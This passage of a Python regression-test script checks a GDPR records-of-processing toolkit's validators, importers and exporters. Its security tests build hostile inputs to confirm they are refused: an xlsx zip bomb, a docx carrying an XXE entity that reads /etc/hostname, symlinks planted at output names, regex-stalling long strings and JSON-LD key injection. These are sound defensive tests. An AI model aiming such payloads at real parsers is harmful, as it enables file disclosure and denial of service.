          and "Traceback" not in proc.stderr, proc.stderr)

    # xlsx zip bomb: 60 MB of one letter in one cell compresses to ~60 KB,
    # well under the 5 MB file cap; the unpacked-size guard must refuse it
    # before openpyxl materialises the string.
    tpl = tmp / "tpl.xlsx"
    subprocess.run([sys.executable, IMPORT_XLSX, "--template", str(tpl)],
                   capture_output=True, text=True)
    bomb = tmp / "bomb.xlsx"
    with zipfile.ZipFile(tpl) as zin, zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == "xl/worksheets/sheet1.xml":
                data = (b'<?xml version="1.0" encoding="UTF-8"?>'
                        b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
                        b'<sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>'
                        + b"a" * (60 * 1024 * 1024) + b'</t></is></c></row></sheetData></worksheet>')
            zout.writestr(item, data)
    proc = subprocess.run([sys.executable, IMPORT_XLSX, str(bomb), "--out",
                           str(tmp / "bomb.yaml")], capture_output=True, text=True)
    check("xlsx-zip-bomb-refused-by-unpacked-size",
          bomb.stat().st_size < 5 * 1024 * 1024 and proc.returncode == 1
          and "unpacks to" in proc.stderr and not (tmp / "bomb.yaml").exists(),
          proc.stderr)

    # Importers must never overwrite their own input.
    sheet = tmp / "own.csv"
    sheet.write_text("id,name,role,status\nx,X,controller,active\n")
    proc = subprocess.run([sys.executable, IMPORT_XLSX, str(sheet), "--out",
                           str(sheet)], capture_output=True, text=True)
    check("xlsx-import-refuses-to-overwrite-sheet",
          proc.returncode == 1 and "must differ from SHEET" in proc.stderr
          and sheet.read_text().startswith("id,name"), proc.stderr)
    man = tmp / "own.json"
    man.write_text(_json.dumps(_manifest()))
    proc = subprocess.run([sys.executable, IMPORT, str(man), str(EXAMPLE),
                           "--activity", "x", "--role", "controller", "--out",
                           str(man)], capture_output=True, text=True)
    check("dpia-import-refuses-to-overwrite-manifest",
          proc.returncode == 1 and "must differ from the manifest" in proc.stderr
          and man.read_text().startswith("{"), proc.stderr)

    # An entity name longer than a filename component used to raise
    # "File name too long" from both renderers.
    reg = base()
    reg["entity"]["name"] = "A" * 300
    path = tmp / "longname.yaml"
    path.write_text(yaml.safe_dump(reg, sort_keys=False))
    proc = subprocess.run([sys.executable, BUILD, str(path), "--outdir",
                           str(tmp / "longname")], capture_output=True, text=True)
    proc2 = subprocess.run([sys.executable, EXPORT, str(path), "--outdir",
                            str(tmp / "longname")], capture_output=True, text=True)
    check("long-entity-name-filename-capped",
          proc.returncode == 0 and proc2.returncode == 0
          and len(list((tmp / "longname").glob("*.docx"))) == 2
          and len(list((tmp / "longname").glob("*.jsonld"))) == 1,
          proc.stderr, proc2.stderr)
    return ok


def run_v12_3(tmp):
    """v0.12.3: the review-pass fixes — sheet silence is never a merge fact,
    blank role refused, dpia_ref shape and the closed Art. 49 vocabulary
    validated, calendar dates, xlsx text fidelity, clean errors on an
    unwritable --outdir, importers leave nothing behind on a failed
    validation, non-tri-state DPIA conclusions refused, and the bundled
    OOXML well-formedness check that replaces "skip" in CI."""
    import json as _json
    import zipfile
    ok = True
    CHECK = ROOT / "scripts" / "check_ooxml.py"

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(s)
            ok = False

    def clean(proc):
        return "Traceback" not in proc.stderr

    # 1. A sheet stating only id/role/name must not conflict with, or overwrite,
    #    the register's values for the fields it is silent on — and the
    #    recipient third-country flag survives (the transfer gate stays armed).
    sparse = tmp / "v123-sparse.csv"
    sparse.write_text("id,name,role,purposes\nhr-recruitment,"
                      "Recruitment and candidate management,controller,\n")
    out = tmp / "v123-sparse.yaml"
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(sparse), "--into", str(EXAMPLE),
         "--out", str(out)], capture_output=True, text=True,
    )
    entry = {}
    if out.exists():
        entry = next((a for a in yaml.safe_load(out.read_text())["activities"]
                      if a.get("id") == "hr-recruitment"), {})
    check("xlsx-merge-sheet-silence-is-not-a-conflict",
          proc.returncode == 0 and "CONFLICT" not in proc.stderr
          and isinstance(entry.get("purposes"), list)
          and any(r.get("third_country") is True
                  for r in entry.get("recipients", []) if isinstance(r, dict))
          and "field_provenance" not in entry and clean(proc),
          proc.stdout, proc.stderr)

    # 2. A blank role is a fact the sheet must state, never a default.
    norole = tmp / "v123-norole.csv"
    norole.write_text("id,name\nx-act,Something\n")
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(norole), "--out", str(tmp / "v123-norole.yaml")],
        capture_output=True, text=True,
    )
    check("xlsx-import-blank-role-refused",
          proc.returncode == 1 and "role is mandatory" in proc.stderr and clean(proc),
          proc.stdout, proc.stderr)

    # 3. dpia_ref shape: wrong types and unknown keys are validation errors.
    reg = base()
    reg["activities"][0]["dpia_ref"] = {"file": ["a"], "date": 20260101,
                                        "art36": {"nested": True}, "bogus": 1}
    p = tmp / "v123-dpiaref.yaml"
    p.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run([sys.executable, VALIDATE, str(p)], capture_output=True, text=True)
    check("dpia-ref-shape-validated",
          proc.returncode == 1 and "dpia_ref.file" in proc.stderr
          and "dpia_ref.date" in proc.stderr and "dpia_ref.art36" in proc.stderr
          and "unknown key(s) ['bogus']" in proc.stderr and clean(proc),
          proc.stdout, proc.stderr)

    # 4. Art. 49 derogation slugs are a closed set.
    reg = base()
    reg["activities"][0]["transfers"][0]["mechanism"] = "art49-because-we-said-so"
    p = tmp / "v123-art49.yaml"
    p.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run([sys.executable, VALIDATE, str(p)], capture_output=True, text=True)
    reg2 = base()
    reg2["activities"][0]["transfers"][0]["mechanism"] = "art49-legal-claims"
    p2 = tmp / "v123-art49-ok.yaml"
    p2.write_text(yaml.safe_dump(reg2, sort_keys=False, allow_unicode=True))
    proc2 = subprocess.run([sys.executable, VALIDATE, str(p2)], capture_output=True, text=True)
    check("art49-derogation-vocabulary-closed",
          proc.returncode == 1 and "mechanism must match" in proc.stderr
          and proc2.returncode == 0 and clean(proc) and clean(proc2),
          proc.stdout, proc.stderr, proc2.stderr)

    # 5. A regex-valid but impossible calendar date, or a date with a trailing
    #    newline, is refused.
    reg = base()
    reg["activities"][0]["review_due"] = "2026-13-45"
    p = tmp / "v123-baddate.yaml"
    p.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    proc = subprocess.run([sys.executable, VALIDATE, str(p)], capture_output=True, text=True)
    reg2 = base()
    reg2["activities"][0]["last_reviewed"] = "2026-01-05\n"
    p2 = tmp / "v123-nldate.yaml"
    p2.write_text(yaml.safe_dump(reg2, sort_keys=False, allow_unicode=True))
    proc2 = subprocess.run([sys.executable, VALIDATE, str(p2)], capture_output=True, text=True)
    check("dates-must-be-real-calendar-dates",
          proc.returncode == 1 and "real ISO date" in proc.stderr
          and proc2.returncode == 1 and clean(proc) and clean(proc2),
          proc.stderr, proc2.stderr)

    # 6. --outdir naming an existing file is a clean exit 1 for build and export.
    afile = tmp / "v123-afile"
    afile.write_text("x")
    proc = subprocess.run(
        [sys.executable, BUILD, str(EXAMPLE), "--outdir", str(afile)],
        capture_output=True, text=True,
    )
    proc2 = subprocess.run(
        [sys.executable, EXPORT, str(EXAMPLE), "--outdir", str(afile)],
        capture_output=True, text=True,
    )
    check("outdir-is-a-file-clean-error",
          proc.returncode == 1 and "cannot use --outdir" in proc.stderr and clean(proc)
          and proc2.returncode == 1 and "cannot use --outdir" in proc2.stderr and clean(proc2),
          proc.stderr, proc2.stderr)

    # 7. An import whose merged register fails validation writes nothing —
    #    no invalid register and no temp file left where a deliverable belongs.
    bad = tmp / "v123-badimport.csv"
    bad.write_text("id,name,role,recipients,third_country_recipients\n"
                   "new-act,New,controller,US vendor,US vendor\n")
    out = tmp / "v123-badimport.yaml"
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(bad), "--out", str(out)],
        capture_output=True, text=True,
    )
    check("import-invalid-result-leaves-no-file",
          proc.returncode == 3 and not out.exists()
          and not list(tmp.glob("v123-badimport.yaml*"))
          and "nothing was written" in proc.stderr and clean(proc),
          proc.stdout, proc.stderr)

    # 8. A declared consultation conclusion that is not true/false/"conditional"
    #    is refused instead of being copied verbatim into dpia_ref.art36.
    manifest = {"systemName": "Loose Ends", "date": "2026-07-25",
                "jurisdictions": ["eu-gdpr"],
                "regulatorConclusions": {"eu-gdpr": {"priorConsultation": "maybe later"}},
                "blocks": []}
    mpath = tmp / "v123-loose.json"
    mpath.write_text(_json.dumps(manifest))
    proc = subprocess.run(
        [sys.executable, IMPORT, str(mpath), str(EXAMPLE), "--activity", "loose",
         "--role", "controller", "--out", str(tmp / "v123-loose.yaml")],
        capture_output=True, text=True,
    )
    check("dpia-import-non-tristate-conclusion-refused",
          proc.returncode == 1 and "not true, false or" in proc.stderr and clean(proc),
          proc.stdout, proc.stderr)

    # 9. The bundled well-formedness check rejects a docx whose XML carries a
    #    character XML 1.0 forbids, and accepts the built records.
    built = sorted((tmp / "out").glob("*.docx"))
    good = subprocess.run([sys.executable, str(CHECK), *map(str, built)],
                          capture_output=True, text=True) if built else None
    broken = tmp / "v123-broken.docx"
    if built:
        with zipfile.ZipFile(built[0]) as src, zipfile.ZipFile(broken, "w") as dst:
            for item in src.infolist():
                data = src.read(item.filename)
                if item.filename == "word/document.xml":
                    data = data.replace(b"</w:body>", b"<w:p><w:r><w:t>\x0b</w:t></w:r></w:p></w:body>")
                dst.writestr(item, data)
    badproc = subprocess.run([sys.executable, str(CHECK), str(broken)],
                             capture_output=True, text=True) if built else None
    # A DOCTYPE (the only vehicle for entity expansion or an external entity)
    # is refused before parsing — no OOXML part carries one.
    dtd = tmp / "v123-dtd.docx"
    if built:
        with zipfile.ZipFile(built[0]) as src, zipfile.ZipFile(dtd, "w") as dst:
            for item in src.infolist():
                data = src.read(item.filename)
                if item.filename == "word/document.xml":
                    i = data.index(b"?>") + 2
                    data = (data[:i] + b'<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/hostname">]>'
                            + data[i:].replace(b"</w:body>", b"<w:p><w:r><w:t>&e;</w:t></w:r></w:p></w:body>"))
                dst.writestr(item, data)
    dtdproc = subprocess.run([sys.executable, str(CHECK), str(dtd)],
                             capture_output=True, text=True) if built else None
    check("bundled-ooxml-check-accepts-good-rejects-control-char-and-dtd",
          bool(built) and good.returncode == 0
          and badproc.returncode == 1 and "not well-formed" in badproc.stderr
          and dtdproc.returncode == 1 and "DOCTYPE" in dtdproc.stderr,
          good.stderr if good else "no built records found\n",
          badproc.stderr if badproc else "", dtdproc.stderr if dtdproc else "")

    # 9b. Importers never write through a symlink: a link planted at --out is
    #     replaced by a regular file and its target is untouched (the temp file
    #     is created exclusively under a random name, so a pre-planted
    #     "<out>.tmp" has nothing to catch).
    victim = tmp / "v123-victim.txt"
    victim.write_text("victim\n")
    link = tmp / "v123-linked-out.yaml"
    try:
        link.symlink_to(victim)
        linkable = True
    except OSError:
        linkable = False
    csvp = tmp / "v123-link.csv"
    csvp.write_text("id,name,role\nhr-recruitment,Recruitment and candidate management,controller\n")
    proc = subprocess.run(
        [sys.executable, IMPORT_XLSX, str(csvp), "--into", str(EXAMPLE), "--out", str(link)],
        capture_output=True, text=True,
    ) if linkable else None
    check("import-output-never-written-through-symlink",
          (not linkable) or (
              proc.returncode == 0 and victim.read_text() == "victim\n"
              and not link.is_symlink() and link.is_file()
              and not list(tmp.glob(".v123-linked-out.yaml.*")) and clean(proc)),
          proc.stdout if proc else "", proc.stderr if proc else "")

    # 10. Without the external validator the build still validates (bundled
    #     check) and never prints "skipping".
    proc = subprocess.run(
        [sys.executable, BUILD, str(EXAMPLE), "--outdir", str(tmp / "v123-novalidator"),
         "--validator", str(tmp / "no-such-validator.py")],
        capture_output=True, text=True,
    )
    check("build-never-skips-ooxml-check",
          proc.returncode == 0
          and proc.stdout.count("docx validation passed") == 2
          and "well-formedness check" in proc.stdout
          and "skipping" not in proc.stderr and clean(proc),
          proc.stdout, proc.stderr)

    # 11. seed.py instantiates seeds and vendor seeds into a register that
    #     validates, keeps the honesty invariants, refuses unknown ids and
    #     duplicate activity ids, and never writes in place.
    SEED = ROOT / "scripts" / "seed.py"
    out = tmp / "v123-seeded.yaml"
    proc = subprocess.run(
        [sys.executable, str(SEED), "--seeds", "website-analytics,hr-payroll",
         "--vendors", "aws,stripe", "--entity-name", "Seed Test", "--out", str(out)],
        capture_output=True, text=True,
    )
    seeded = yaml.safe_load(out.read_text()) if out.exists() else {}
    acts = seeded.get("activities", []) if isinstance(seeded, dict) else []
    listing = subprocess.run([sys.executable, str(SEED), "--list"],
                             capture_output=True, text=True)
    dup = subprocess.run(
        [sys.executable, str(SEED), "--seeds", "website-analytics", "--into", str(out),
         "--out", str(tmp / "v123-seeded2.yaml")], capture_output=True, text=True)
    unknown = subprocess.run(
        [sys.executable, str(SEED), "--seeds", "no-such-seed", "--out", str(tmp / "v123-x.yaml")],
        capture_output=True, text=True)
    inplace = subprocess.run(
        [sys.executable, str(SEED), "--vendors", "zoom", "--into", str(out), "--out", str(out)],
        capture_output=True, text=True)
    check("seed-script-instantiates-honestly",
          proc.returncode == 0 and len(acts) == 2
          and all(a.get("provenance") == "assumed" and a.get("toms") == "unknown" for a in acts)
          and set(seeded.get("vendors", {})) == {"aws", "stripe"}
          and all(v.get("third_country") == "unknown" for v in seeded["vendors"].values())
          and listing.returncode == 0 and listing.stdout.count("\n") >= 25
          and dup.returncode == 1 and "already has" in dup.stderr
          and unknown.returncode == 1 and "unknown seed id" in unknown.stderr
          and inplace.returncode == 1 and "in place" in inplace.stderr
          and all(clean(p) for p in (proc, listing, dup, unknown, inplace)),
          proc.stdout, proc.stderr, dup.stderr, unknown.stderr, inplace.stderr)

    # 12. The pinned DPV namespaces/version the export uses agree with the
    #     vendored snapshot (the loader refuses a drift; this pins it in CI).
    sys.path.insert(0, str(ROOT / "scripts"))
    from validate_register import DPV_NAMESPACES, DPV_VERSION  # noqa: E402
    snap = yaml.safe_load((ROOT / "references" / "dpv" / "dpv-concepts.yaml").read_text())
    check("dpv-pinned-namespaces-match-snapshot",
          snap.get("namespaces") == DPV_NAMESPACES
          and str(snap.get("dpv_version")) == DPV_VERSION)
    return ok


def run_v12_4(tmp):
    """v0.12.4: the security-pass fixes — rendered records and the export are
    never written through a symlink planted at their predictable names, and
    the retention / special-category regexes stay linear on long input."""
    ok = True

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for s in streams:
                sys.stderr.write(s)
        ok = ok and passed

    def clean(proc):
        return "Traceback" not in proc.stderr

    # 1. Render and export never write through a symlink: a link planted at
    #    each predictable output name (docx per role, xlsx, jsonld) is replaced
    #    by a regular file and its target is untouched; no temp file is left.
    outdir = tmp / "v124-out"
    outdir.mkdir()
    victim = outdir / "v124-victim.txt"
    victim.write_text("victim\n")
    today = datetime.date.today().isoformat()
    names = [f"RoPA_Example_GRC_Software_Ltd_Controller_{today}.docx",
             f"RoPA_Example_GRC_Software_Ltd_Processor_{today}.docx",
             f"RoPA_Example_GRC_Software_Ltd_{today}.xlsx",
             f"RoPA_Example_GRC_Software_Ltd_{today}.jsonld"]
    try:
        for n in names:
            (outdir / n).symlink_to(victim)
        linkable = True
    except OSError:
        linkable = False
    if linkable:
        build = subprocess.run(
            [sys.executable, BUILD, str(EXAMPLE), "--outdir", str(outdir), "--format", "both"],
            capture_output=True, text=True)
        export = subprocess.run(
            [sys.executable, EXPORT, str(EXAMPLE), "--outdir", str(outdir)],
            capture_output=True, text=True)
        outs = [outdir / n for n in names]
        check("render-and-export-never-written-through-symlink",
              build.returncode == 0 and export.returncode == 0
              and victim.read_text() == "victim\n"
              and all(not o.is_symlink() and o.is_file() and o.stat().st_size > 0 for o in outs)
              and not list(outdir.glob(".RoPA_*.tmp"))
              and clean(build) and clean(export),
              build.stdout, build.stderr, export.stdout, export.stderr)
    else:
        check("render-and-export-never-written-through-symlink", True)

    # 2. A long digit run in retention.limit (well under the 5 MB loader cap)
    #    used to stall the validator for hours (quadratic backtracking in
    #    CONCRETE_PERIOD); a long run of spaces in a data_categories cell did
    #    the same to the xlsx importer (SPECIAL_FLAG). Both must finish fast
    #    and reach the same verdicts as their short forms.
    reg = base()
    reg["activities"][0]["retention"] = {"limit": "tbd " + "1" * 300_000, "criteria": ""}
    longp = tmp / "v124-long-digits.yaml"
    longp.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
    try:
        proc = subprocess.run([sys.executable, VALIDATE, str(longp)],
                              capture_output=True, text=True, timeout=30)
        v_ok = proc.returncode == 3 and "states no actual limit" in proc.stdout + proc.stderr
        v_out = proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        v_ok, v_out = False, "validator did not finish within 30 s\n"
    # The importer's cell regex and the validator's period regex, timed
    # in-process on a megabyte of the pathological character: the old
    # patterns took minutes to hours here, the bounded ones milliseconds.
    import time as _time
    sys.path.insert(0, str(ROOT / "scripts"))
    from validate_register import CONCRETE_PERIOD  # noqa: E402
    from import_xlsx import SPECIAL_FLAG  # noqa: E402
    t0 = _time.monotonic()
    p_hit = CONCRETE_PERIOD.search("tbd " + "1" * 1_000_000)
    f_hit = SPECIAL_FLAG.search("Health data" + " " * 1_000_000)
    elapsed = _time.monotonic() - t0
    i_ok = elapsed < 5 and p_hit is None and f_hit is None \
        and CONCRETE_PERIOD.search("7 years as necessary") is not None \
        and SPECIAL_FLAG.search(" Health data [art9] ").group(1) == "art9"
    i_out = f"regex pass took {elapsed:.1f} s (budget 5 s)\n"
    check("long-input-regexes-stay-linear", v_ok and i_ok, v_out, i_out)
    return ok


def run_v13(tmp):
    """v0.13.0: the audit fixes — validator gaps that let a materially wrong
    register pass, data loss on merge, export/render robustness."""
    import json as _json
    ok = True
    DIFF = ROOT / "scripts" / "diff_register.py"
    SEED = ROOT / "scripts" / "seed.py"
    CHECK = ROOT / "scripts" / "check_ooxml.py"
    d = tmp / "v13"
    d.mkdir()

    def check(name, passed, *streams):
        nonlocal ok
        print(f"{'PASS' if passed else 'FAIL'}  {name}")
        if not passed:
            for st in streams:
                sys.stderr.write(st if isinstance(st, str) else repr(st) + "\n")
        ok = ok and passed

    def clean(proc):
        return "Traceback" not in proc.stderr

    def write(name, reg):
        path = d / f"{name}.yaml"
        path.write_text(yaml.safe_dump(reg, sort_keys=False, allow_unicode=True))
        return path

    def validate(reg, name):
        return subprocess.run([sys.executable, VALIDATE, str(write(name, reg))],
                              capture_output=True, text=True)

    def run(*cmd):
        return subprocess.run([sys.executable, *map(str, cmd)],
                              capture_output=True, text=True)

    # 1. A special_category value outside art9/art10 (or an unknown key on a
    #    data category) is an error — a typo no longer switches off the
    #    Art. 9/10 basis requirement.
    procs = []
    for i, dc in enumerate(({"name": "Health", "special_category": "Art. 9"},
                            {"name": "Health", "special_category": True},
                            {"name": "Health", "special": "art9"})):
        reg = base()
        reg["activities"][0]["data_categories"].append(dc)
        reg["activities"][0].pop("special_category_basis")
        reg["activities"][0]["data_categories"] = [
            c for c in reg["activities"][0]["data_categories"]
            if c.get("special_category") != "art10"]
        procs.append(validate(reg, f"sc{i}"))
    check("special-category-typo-is-an-error",
          all(pr.returncode == 1 and clean(pr) for pr in procs)
          and "special_category must be art9, art10" in procs[0].stderr
          and "unknown key(s) ['special']" in procs[2].stderr,
          *(pr.stderr for pr in procs))

    # 2. A non-boolean third_country on a local recipient is an error — a
    #    "yes" string no longer disarms the transfer-coherence gate.
    reg = base()
    reg["activities"][0]["recipients"][0]["third_country"] = "yes"
    reg["activities"][0]["transfers"] = "none"
    proc = validate(reg, "tc-yes")
    check("local-third-country-must-be-boolean",
          proc.returncode == 1 and "third_country must be true, false" in proc.stderr,
          proc.stderr)

    # 3. Per-recipient coverage: when every transfer names its recipient, a
    #    third-country recipient no transfer names is a contradiction; an
    #    unlinked transfer still covers everything.
    reg = base()
    a0 = reg["activities"][0]
    a0["recipients"].append({"name": "India support BPO", "third_country": True})
    a0["transfers"][0]["recipient"] = "Applicant-tracking SaaS provider (processor)"
    proc = validate(reg, "cover-linked")
    del a0["transfers"][0]["recipient"]
    proc2 = validate(reg, "cover-unlinked")
    check("transfer-coverage-checked-per-recipient",
          proc.returncode == 3 and "India support BPO" in proc.stderr
          and "no transfers entry covers" in proc.stderr
          and proc2.returncode == 0, proc.stderr, proc2.stderr)

    # 4. Retention vagueness: an event-tied limit is a limit; "permanently"
    #    and "as long as necessary, reviewed every 12 months" are not.
    want = {"As long as the employment contract lasts": 0,
            "As long as the customer account remains open": 0,
            "Permanently": 3,
            "As long as necessary, reviewed every 12 months": 3,
            "7 years as necessary for tax law": 0}
    got = {}
    for i, limit in enumerate(want):
        reg = base()
        reg["activities"][0]["retention"] = {"limit": limit}
        got[limit] = validate(reg, f"ret{i}").returncode
    check("retention-vagueness-reads-the-limit", got == want, f"{got}\n")

    # 5. Art. 30(1)(e): the Art. 49(1) second-subparagraph route needs its
    #    safeguards documented.
    reg = base()
    t = reg["activities"][0]["transfers"][0]
    t["mechanism"] = "art49-legitimate-interests"
    del t["docs"]
    proc = validate(reg, "a49li-nodocs")
    t["docs"] = "Compelling-interest assessment 2026-03; SA informed"
    proc2 = validate(reg, "a49li-docs")
    check("art49-legitimate-interests-needs-safeguard-docs",
          proc.returncode == 1 and "documentation of the" in proc.stderr
          and proc2.returncode == 0, proc.stderr, proc2.stderr)

    # 6. A UK-only instrument on a register without uk-gdpr draws a warning.
    reg = base()
    reg["jurisdictions"] = ["eu-gdpr"]
    reg["activities"][0]["transfers"][0]["mechanism"] = "idta"
    proc = validate(reg, "idta-eu")
    check("uk-instrument-without-uk-gdpr-warns",
          proc.returncode == 0 and "UK GDPR instrument" in proc.stderr, proc.stderr)

    # 7. Wrong-typed and malformed values fail clean (exit 1, no traceback).
    def m(fn):
        reg = base()
        fn(reg)
        return reg
    a = lambda reg: reg["activities"][0]  # noqa: E731
    bad = {
        "data_categories-bool": m(lambda r: a(r).update(data_categories=True)),
        "recipients-int-with-link": m(lambda r: (
            a(r).update(recipients=5),
            a(r)["transfers"][0].update(recipient="x"))),
        "purposes-bool-item": m(lambda r: a(r).update(purposes=[True])),
        "schema_version-bool": m(lambda r: r.update(schema_version=True)),
        "representative-yes": m(lambda r: r["entity"].update(representative="yes")),
        "dpo-unknown-key": m(lambda r: r["entity"].update(dpo={"foo": "bar"})),
        "retention-extra-key": m(lambda r: a(r)["retention"].update({"@id": "#entity"})),
        "id-with-space": m(lambda r: a(r).update(id="hr recruitment")),
        "id-entity-reserved": m(lambda r: a(r).update(id="entity")),
        "lone-surrogate": m(lambda r: a(r).update(toms="abc\ud800def")),
    }
    results = {}
    for name, reg in bad.items():
        path = d / f"bad-{name}.yaml"
        # safe_dump refuses a lone surrogate; write that one by hand.
        text = yaml.safe_dump(reg, sort_keys=False) if name != "lone-surrogate" \
            else EXAMPLE.read_text().replace(
                'toms: "Per ISMS v4 (ISO', 'toms: "\\uD800 Per ISMS v4 (ISO', 1)
        path.write_text(text)
        pr = subprocess.run([sys.executable, VALIDATE, str(path)],
                            capture_output=True, text=True)
        results[name] = (pr.returncode, clean(pr))
    check("malformed-values-fail-clean",
          all(v == (1, True) for v in results.values()), f"{results}\n")

    # 8. A processor entry flagging special-category data needs no Art. 9(2)
    #    basis (Art. 30(2) carries none).
    reg = base()
    reg["activities"][1]["data_categories"] = [
        {"name": "Patient records", "special_category": "art9"}]
    proc = validate(reg, "proc-art9")
    check("processor-special-category-needs-no-basis",
          proc.returncode == 0, proc.stderr)

    # 9. diff matches list items by identity: an inserted recipient is one
    #    addition, a reordering is no difference.
    reg = base()
    reg["activities"][0]["recipients"].insert(0, {"name": "New BPO", "third_country": False})
    p_ins = write("diff-ins", reg)
    reg = base()
    reg["activities"][0]["recipients"].reverse()
    p_rev = write("diff-rev", reg)
    proc = run(DIFF, EXAMPLE, p_ins)
    proc2 = run(DIFF, EXAMPLE, p_rev)
    check("diff-matches-list-items-by-identity",
          proc.returncode == 0 and proc.stdout.count("\n") == 1
          and "recipients[New BPO]: absent ->" in proc.stdout
          and "no differences" in proc2.stdout, proc.stdout, proc2.stdout)

    # 10. diff never says "no differences" when facts changed: an activity
    #     without a string id, another top-level key, null vs absent.
    reg = base()
    reg["activities"][1]["id"] = 7
    reg["schema_version"] = 2
    reg["entity"]["representative"] = None
    proc = run(DIFF, EXAMPLE, write("diff-unkeyed", reg), "--json")
    rep = _json.loads(proc.stdout) if proc.returncode == 0 else {}
    check("diff-reports-unkeyed-activities-and-other-keys",
          proc.returncode == 0
          and any("no string id" in u
                  for u in rep.get("activities", {}).get("unkeyed", []))
          and rep.get("other") == [{"field": "schema_version", "old": 1, "new": 2}]
          and {"field": "representative", "old": "not_required", "new": None}
          in rep.get("entity", []), proc.stdout, proc.stderr)

    # 11. seed.py: flags --into would ignore are refused; --vendors alone is
    #     refused up front; a malformed id in --into is no traceback.
    p1 = run(SEED, "--seeds", "hr-payroll", "--into", EXAMPLE, "--out",
             d / "s1.yaml", "--entity-name", "Foo")
    p2 = run(SEED, "--vendors", "aws", "--out", d / "s2.yaml")
    reg = base()
    reg["activities"][0]["id"] = ["a", "b"]
    p3 = run(SEED, "--seeds", "hr-payroll", "--into", write("seed-listid", reg),
             "--out", d / "s3.yaml")
    check("seed-refuses-ignored-flags-and-vendors-alone",
          p1.returncode == 1 and "only apply to a new register" in p1.stderr
          and p2.returncode == 1 and "--vendors alone" in p2.stderr
          and p3.returncode == 1 and clean(p3), p1.stderr, p2.stderr, p3.stderr)

    # 12. Export: register mapping keys cannot inject JSON-LD keywords or
    #     compact IRIs (joint_controllers stays free-form, so test there).
    reg = base()
    a0 = reg["activities"][0]
    a0["role"] = "joint"
    a0["joint_controllers"] = {"name": "Partner Ltd", "@type": "dpv:DataProcessor",
                               "dpv:hasName": "Evil Corp"}
    out = d / "exp"
    proc = run(EXPORT, write("jl", reg), "--outdir", out)
    doc = {}
    for f in out.glob("*.jsonld"):
        doc = _json.loads(f.read_text())
    jc = doc.get("dpv:hasProcess", [{}])[0].get("jointControllers", {}) if doc else {}
    check("export-neutralises-jsonld-keys-in-register-data",
          proc.returncode == 0 and set(jc) == {"name", "_type", "dpv_hasName"},
          proc.stderr, f"{jc}\n")

    # 13. An xlsx cell over Excel's 32,767-character limit is refused, never
    #     silently truncated; the docx renders it.
    reg = base()
    reg["activities"][0]["toms"] = "x" * 40000
    path = write("longcell", reg)
    proc = run(BUILD, path, "--outdir", d / "lc", "--format", "both")
    proc2 = run(BUILD, path, "--outdir", d / "lc2", "--format", "docx")
    check("xlsx-overlong-cell-refused-not-truncated",
          proc.returncode == 1 and "Excel's limit" in proc.stderr
          and proc2.returncode == 0, proc.stderr, proc2.stderr)

    # 14. Non-Latin entity names keep distinct filenames.
    outs = d / "cjk"
    for i, nm in enumerate(("株式会社サンプル", "株式会社テスト")):
        reg = base()
        reg["entity"]["name"] = nm
        run(EXPORT, write(f"cjk{i}", reg), "--outdir", outs)
    files = sorted(f.name for f in outs.glob("*.jsonld"))
    check("non-latin-entity-names-get-distinct-filenames",
          len(files) == 2 and all("株式会社" in f for f in files), f"{files}\n")

    # 15. check_ooxml reports, never crashes, on an unknown declared encoding.
    import zipfile as _zf
    bogus = d / "enc.docx"
    with _zf.ZipFile(bogus, "w") as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0" encoding="x-bogus"?><a/>')
        z.writestr("word/document.xml", "<a/>")
    proc = run(CHECK, bogus)
    check("ooxml-check-reports-bad-encoding-cleanly",
          proc.returncode == 1 and clean(proc) and "not well-formed" in proc.stderr,
          proc.stderr)

    # 16. A tiny workbook declaring a far cell stays bounded in time/memory.
    import time as _time
    from openpyxl import Workbook
    wb = Workbook()
    ws = wb.active
    ws.append(["id", "name", "role"])
    ws.append(["far-cell", "Far", "controller"])
    ws["XFD1048576"] = "x"
    far = d / "far.xlsx"
    wb.save(far)
    t0 = _time.monotonic()
    try:
        # Bounded: an unbounded reader asks for ~10^10 cells here.
        proc = subprocess.run([sys.executable, str(IMPORT_XLSX), str(far), "--out",
                               str(d / "far.yaml")], capture_output=True,
                              text=True, timeout=120)
        far_ok, far_err = proc.returncode == 0 and clean(proc), proc.stderr
    except subprocess.TimeoutExpired:
        far_ok, far_err = False, "timed out after 120 s\n"
    took = _time.monotonic() - t0
    check("xlsx-far-cell-workbook-stays-bounded",
          far_ok and took < 60, far_err, f"took {took:.1f}s\n")

    # 17. Merge keeps {vendor: slug} references (matched by registry name).
    reg = base()
    reg["vendors"] = {"ats": {"name": "Applicant-tracking SaaS provider (processor)",
                              "third_country": True}}
    reg["activities"][0]["recipients"][0] = {"vendor": "ats"}
    into = write("vendor-into", reg)
    sheet = d / "vendor.csv"
    sheet.write_text("id,role,recipients\nhr-recruitment,controller,"
                     "Applicant-tracking SaaS provider (processor); "
                     "Hiring managers and HR (internal)\n")
    outp = d / "vendor-out.yaml"
    proc = run(IMPORT_XLSX, sheet, "--into", into, "--out", outp)
    merged = yaml.safe_load(outp.read_text()) if outp.exists() else {}
    recs = merged.get("activities", [{}])[0].get("recipients") if merged else None
    check("xlsx-merge-keeps-vendor-references",
          proc.returncode == 0 and recs and recs[0] == {"vendor": "ats"},
          proc.stderr, f"{recs}\n")

    # 18. Sub-fields the sheet does not state survive a merge, and equal
    #     values are no conflict.
    sheet = d / "sub.csv"
    sheet.write_text("id,role,retention_limit,transfers\n"
                     "hr-recruitment,controller,"
                     "6 months after process close (unsuccessful candidates),"
